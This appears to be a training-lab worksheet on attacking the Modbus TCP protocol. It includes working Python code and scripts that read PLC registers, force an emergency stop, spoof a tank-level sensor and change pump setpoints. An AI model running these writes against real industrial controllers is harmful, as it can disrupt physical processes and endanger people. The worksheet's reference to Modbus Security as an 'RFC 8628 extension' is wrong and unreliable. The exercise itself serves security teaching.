# Lab 2 — Modbus Protocol Exploitation

**Difficulty:** ⭐⭐  
**Time:** 30 minutes  
**Tools:** `01_modbus_recon.py`, `02_modbus_attack.py`, `pymodbus`

---

## Objectives

1. Read all PLC register values without credentials
2. Understand the Modbus function code model
3. Perform three distinct attacks: emergency stop, sensor spoofing, setpoint manipulation
4. Write a custom Python Modbus client from scratch

---

## Background

**Modbus TCP** was designed in 1979 and has no authentication or encryption. Any host that can reach port 502 can read and write all registers. It remains the most widely deployed industrial protocol.

A Modbus TCP transaction:
```
Client → Server:  MBAP header (6 bytes) + PDU (function code + data)
Server → Client:  MBAP header + response PDU

Function Codes used in this lab:
  FC3  (0x03) — Read Holding Registers
  FC6  (0x06) — Write Single Register
  FC16 (0x10) — Write Multiple Registers
```

**OpenPLC register map for this lab:**
```
HR0  tank_level       0-1000 (= 0.0-100.0%)  written by simulator
HR1  inlet_flow       0-100 L/min             written by simulator
HR2  pump_1_cmd       0/1                     written by PLC logic
HR3  pump_2_cmd       0/1                     written by PLC logic
HR4  alarm_high       0/1                     written by PLC logic
HR5  alarm_low        0/1                     written by PLC logic
HR6  setpoint_high    default 800             WRITABLE
HR7  setpoint_low     default 200             WRITABLE
HR8  emergency_stop   0/1                     WRITABLE
HR9  scan_counter     auto-increment
```

---

## Tasks

### Task 2.1 — Full Register Read

```bash
python3 scripts/01_modbus_recon.py
```

Note the register values. Now run in live mode and watch the level change:
```bash
python3 scripts/01_modbus_recon.py --live
```

**Questions:**
- Is the tank filling or draining right now?
- What is the scan counter doing? What does a suddenly-stopped counter mean?
- How does the pump control logic behave around the setpoints?

---

### Task 2.2 — Write Your Own Modbus Client

Without using the pre-built scripts, write a Python one-liner to read the tank level:

```python
python3 -c "
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient('192.168.10.10', port=502)
c.connect()
r = c.read_holding_registers(0, count=10, slave=1)
print('Registers:', r.registers)
c.close()
"
```

Now write a value:
```python
python3 -c "
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient('192.168.10.10', port=502)
c.connect()
# Set emergency stop to 1
c.write_register(8, 1, slave=1)
print('Written. Reading back:')
r = c.read_holding_registers(8, 1, slave=1)
print('HR8 =', r.registers[0])
c.close()
"
```

Remember to restore: change the last `1` to `0`.

---

### Task 2.3 — Attack 1: Emergency Stop Injection

```bash
python3 scripts/02_modbus_attack.py 1
```

**Watch FUXA SCADA** (http://localhost:1881) during the attack.

**Questions:**
- How quickly did the pump stop after writing HR8=1?
- What happens to the tank level over the next 30 seconds?
- How would an operator notice this in a real plant?

---

### Task 2.4 — Attack 2: Sensor Data Manipulation

Restore first: `python3 scripts/02_modbus_attack.py 4`

```bash
python3 scripts/02_modbus_attack.py 2
```

This writes HR0=950 every 500ms, making the PLC believe the tank is 95% full.

**Questions:**
- Does the pump stop even though the tank is actually at a different level?
- Can the PLC tell the difference between a real sensor reading and an injected one?
- What real-world attack does this resemble? (Hint: Ukraine water treatment 2021)

---

### Task 2.5 — Attack 3: Setpoint Manipulation

Restore first: `python3 scripts/02_modbus_attack.py 4`

```bash
python3 scripts/02_modbus_attack.py 3
```

Then monitor to see the changed behaviour:
```bash
python3 scripts/01_modbus_recon.py --live
```

**Questions:**
- The setpoints were changed from 800/200 to 990/10. What does this mean operationally?
- This is called a "slow burn" attack. Why?
- How long would it take an operator to notice without an IDS?

---

### Task 2.6 — Bonus: Modbus Packet Crafting

Use raw sockets (no library) to manually craft and send a Modbus read packet:

```python
python3 -c "
import socket, struct

# Modbus TCP MBAP header + PDU to read 10 holding registers from addr 0
tid = 1       # transaction ID
proto = 0     # always 0 for Modbus TCP
length = 6    # remaining bytes
unit = 1      # slave/unit ID
fc = 3        # FC3: read holding registers
start = 0     # starting address
count = 10    # number of registers

packet = struct.pack('>HHHBBHH', tid, proto, length, unit, fc, start, count)
print('Raw packet:', packet.hex())

s = socket.socket()
s.connect(('192.168.10.10', 502))
s.send(packet)
resp = s.recv(256)
print('Response:', resp.hex())

# Parse response
# MBAP (6) + unit (1) + fc (1) + byte_count (1) + data
data = resp[9:]
regs = struct.unpack(f'>{len(data)//2}H', data)
print('Registers:', regs)
s.close()
"
```

---

## Discussion

1. Modbus was designed for reliability on closed serial networks. Was it designed for security?
2. What would an authentication layer look like for Modbus?
3. **Modbus Security** (RFC 8628 extension) exists — why isn't it widely deployed?
4. What IDS signature would detect attack 2 (sensor spoofing)?

---

See [solutions/lab2_solutions.md](solutions/lab2_solutions.md) for expected outputs and answers.
